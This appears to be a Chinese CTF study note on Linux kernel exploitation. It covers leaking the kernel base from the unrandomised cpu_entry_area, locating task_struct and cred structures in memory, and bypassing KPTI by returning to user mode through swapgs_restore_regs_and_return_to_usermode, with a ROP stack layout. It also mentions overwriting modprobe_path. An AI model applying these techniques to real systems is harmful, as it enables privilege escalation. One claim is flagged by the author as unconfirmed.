> `cpu_entry_area` contains all the data and code needed to allow the CPU to hand control over to the kernel. You can see its definition in [`arch/x86/include/asm/cpu_entry_area.h`](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/tree/arch/x86/include/asm/cpu_entry_area.h): it contains
>
> - the GDT;
> - the entry stack;
> - the TSS;
> - a set of trampolines;
> - the exception stacks;
> - debug stores and buffers.
>
> The trampolines contain the entry points for syscalls; see for example [`arch/x86/entry/entry_64.S`](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/tree/arch/x86/entry/entry_64.S) which defines the entry point for 64-bit calls.

里面存储了一些cpu与内核之间需要共享的信息

对于kernel pwn来说我们只需要知道,这个区域存储着一些`.text`段的指针

并且最棒的是这个区域不参与地址随机化,所以这个区域完全可以用来泄露基址

```c
pwndbg> telescope 0xfffffe0000000004 20
00:0000│  0xfffffe0000000004 —▸ 0xffffffff90e08e00 ◂— nop
01:0008│  0xfffffe000000000c ◂— 0x10114000000000
02:0010│  0xfffffe0000000014 —▸ 0xffffffff90e08e03 ◂— nop
03:0018│  0xfffffe000000001c ◂— 0x10162000000000
04:0020│  0xfffffe0000000024 —▸ 0xffffffff90e08e02 ◂— nop
05:0028│  0xfffffe000000002c ◂— 0x1011a000000000
06:0030│  0xfffffe0000000034 —▸ 0xffffffff90e0ee00 ◂— nop
07:0038│  0xfffffe000000003c ◂— 0x100d0000000000
08:0040│  0xfffffe0000000044 —▸ 0xffffffff90e0ee00 ◂— nop
09:0048│  0xfffffe000000004c ◂— 0x100d3000000000
0a:0050│  0xfffffe0000000054 —▸ 0xffffffff90e08e00 ◂— nop
0b:0058│  0xfffffe000000005c ◂— 0x100d6000000000
0c:0060│  0xfffffe0000000064 —▸ 0xffffffff90e08e00 ◂— nop
0d:0068│  0xfffffe000000006c ◂— 0x100d9000000000
0e:0070│  0xfffffe0000000074 —▸ 0xffffffff90e08e00 ◂— nop
0f:0078│  0xfffffe000000007c ◂— 0x100dc000000000
10:0080│  0xfffffe0000000084 —▸ 0xffffffff90e08e01 ◂— nop
11:0088│  0xfffffe000000008c ◂— 0x100df000000000
12:0090│  0xfffffe0000000094 —▸ 0xffffffff90e08e00 ◂— nop
13:0098│  0xfffffe000000009c ◂— 0x100e2000000000
```

## task_struct

在Linux下，对于每一个进程，内核都会申请一块struct task_struct结构体来保存进程信息 由全局结构体init_task为链表头，由struct list_head children双向循环链表链接其他进程的task_struct

特别要注意到，struct list_head children中的next指针指向的是下一个task_struct中**children成员 + 0x10**，而非task_struct头部或list_head的next指针

## 内存搜索进程

当我们获得了搜索内存的能力之后,为了进一步的提权,就需要找到cred或者task_struct结构体

但是在茫茫二进制中如何找到这些数据是一个难题

但好在我们可以利用一些标志性的数据来判断是否命中

例如`prctl(PR_SET_NAME,"new_process_name")`可以修改本进程`comm`字段的内容,而comm附近有存在cred指针

又或者利用`init_task`不停遍历所有的task_struct结构体,然后通过pid,canary,comm等确认结构体

对于init_task对应的pid 0进程而言，pid和t_pid均为0，stack_canary为低八位为0其他位不为0的8字节数，comm通常为”swapper/0″

## bypass_kpti

KPTI中每个进程有两套页表——内核态页表与用户态页表(两个地址空间)。内核态页表只能在内核态下访问，可以创建到内核和用户的映射（不过用户空间受SMAP和SMEP保护）。用户态页表只包含用户空间。不过由于涉及到上下文切换，所以在用户态页表中必须包含部分内核地址，用来建立到中断入口和出口的映射。

当中断在用户态发生时，就涉及到切换CR3寄存器，从用户态地址空间切换到内核态的地址空间。中断上半部的要求是尽可能的快，从而切换CR3这个操作也要求尽可能的快。为了达到这个目的，KPTI中将内核空间的PGD和用户空间的PGD连续的放置在一个8KB的内存空间中(**内核态在低位，用户态在高位**).**这段空间必须是8K对齐的**，这样将CR3的切换操作转换为将CR3值的第13位(由低到高)的置位或清零操作，提高了CR3切换的速度。

kernel pwn中需要用到的一般就是在提权后顺利返回到用户态

所以有一种方法就是利用swapgs_restore_regs_and_return_to_usermode这个函数返回

```c
cat /proc/kallsyms| grep swapgs_restore_regs_and_return_to_usermode
arch/x86/entry/entry_64.S

SYM_INNER_LABEL(swapgs_restore_regs_and_return_to_usermode, SYM_L_GLOBAL)

    POP_REGS pop_rdi=0

    /*
     * The stack is now user RDI, orig_ax, RIP, CS, EFLAGS, RSP, SS.
     * Save old stack pointer and switch to trampoline stack.
     */
    movq    %rsp, %rdi
    movq    PER_CPU_VAR(cpu_tss_rw + TSS_sp0), %rsp

    /* Copy the IRET frame to the trampoline stack. */
    pushq    6*8(%rdi)    /* SS */
    pushq    5*8(%rdi)    /* RSP */
    pushq    4*8(%rdi)    /* EFLAGS */
    pushq    3*8(%rdi)    /* CS */
    pushq    2*8(%rdi)    /* RIP */

    /* Push user RDI on the trampoline stack. */
    pushq    (%rdi)

    /*
     * We are on the trampoline stack.  All regs except RDI are live.
     * We can do future final exit work right here.
     */
    STACKLEAK_ERASE_NOCLOBBER

    SWITCH_TO_USER_CR3_STACK scratch_reg=%rdi

    /* Restore RDI. */
    popq    %rdi
    SWAPGS
    INTERRUPT_RETURN
```

纯汇编代码如下：

```
swapgs_restore_regs_and_return_to_usermode

.text:FFFFFFFF81600A34 41 5F                          pop     r15
.text:FFFFFFFF81600A36 41 5E                          pop     r14
.text:FFFFFFFF81600A38 41 5D                          pop     r13
.text:FFFFFFFF81600A3A 41 5C                          pop     r12
.text:FFFFFFFF81600A3C 5D                             pop     rbp
.text:FFFFFFFF81600A3D 5B                             pop     rbx
.text:FFFFFFFF81600A3E 41 5B                          pop     r11
.text:FFFFFFFF81600A40 41 5A                          pop     r10
.text:FFFFFFFF81600A42 41 59                          pop     r9
.text:FFFFFFFF81600A44 41 58                          pop     r8
.text:FFFFFFFF81600A46 58                             pop     rax
.text:FFFFFFFF81600A47 59                             pop     rcx
.text:FFFFFFFF81600A48 5A                             pop     rdx
.text:FFFFFFFF81600A49 5E                             pop     rsi
.text:FFFFFFFF81600A4A 48 89 E7                       mov     rdi, rsp    <<<<<<<<<<<<<<<<<<
.text:FFFFFFFF81600A4D 65 48 8B 24 25+                mov     rsp, gs: 0x5004
.text:FFFFFFFF81600A56 FF 77 30                       push    qword ptr [rdi+30h]
.text:FFFFFFFF81600A59 FF 77 28                       push    qword ptr [rdi+28h]
.text:FFFFFFFF81600A5C FF 77 20                       push    qword ptr [rdi+20h]
.text:FFFFFFFF81600A5F FF 77 18                       push    qword ptr [rdi+18h]
.text:FFFFFFFF81600A62 FF 77 10                       push    qword ptr [rdi+10h]
.text:FFFFFFFF81600A65 FF 37                          push    qword ptr [rdi]
.text:FFFFFFFF81600A67 50                             push    rax
.text:FFFFFFFF81600A68 EB 43                          nop
.text:FFFFFFFF81600A6A 0F 20 DF                       mov     rdi, cr3
.text:FFFFFFFF81600A6D EB 34                          jmp     0xFFFFFFFF81600AA3

.text:FFFFFFFF81600AA3 48 81 CF 00 10+                or      rdi, 1000h
.text:FFFFFFFF81600AAA 0F 22 DF                       mov     cr3, rdi
.text:FFFFFFFF81600AAD 58                             pop     rax
.text:FFFFFFFF81600AAE 5F                             pop     rdi
.text:FFFFFFFF81600AAF FF 15 23 65 62+                call    cs: SWAPGS
.text:FFFFFFFF81600AB5 FF 25 15 65 62+                jmp     cs: INTERRUPT_RETURN

_SWAPGS
.text:FFFFFFFF8103EFC0 55                             push    rbp
.text:FFFFFFFF8103EFC1 48 89 E5                       mov     rbp, rsp
.text:FFFFFFFF8103EFC4 0F 01 F8                       swapgs
.text:FFFFFFFF8103EFC7 5D                             pop     rbp
.text:FFFFFFFF8103EFC8 C3                             retn

_INTERRUPT_RETURN
.text:FFFFFFFF81600AE0 F6 44 24 20 04                 test    byte ptr [rsp+0x20], 4
.text:FFFFFFFF81600AE5 75 02                          jnz     native_irq_return_ldt
.text:FFFFFFFF81600AE7 48 CF                          iretq
```

ROP时,程序流程控制到 mov rdi, rsp 指令时，栈布局如下就行：

```
rsp  ---->  0
            0
            rip
            cs
            rflags
            rsp
            ss
```

然后貌似不能够直接从mov rdi,cr3处开始(还没确认)

此外改modprobe_path也是一个不错的方法，返回后当前进程Segmentation fault也不影响提权
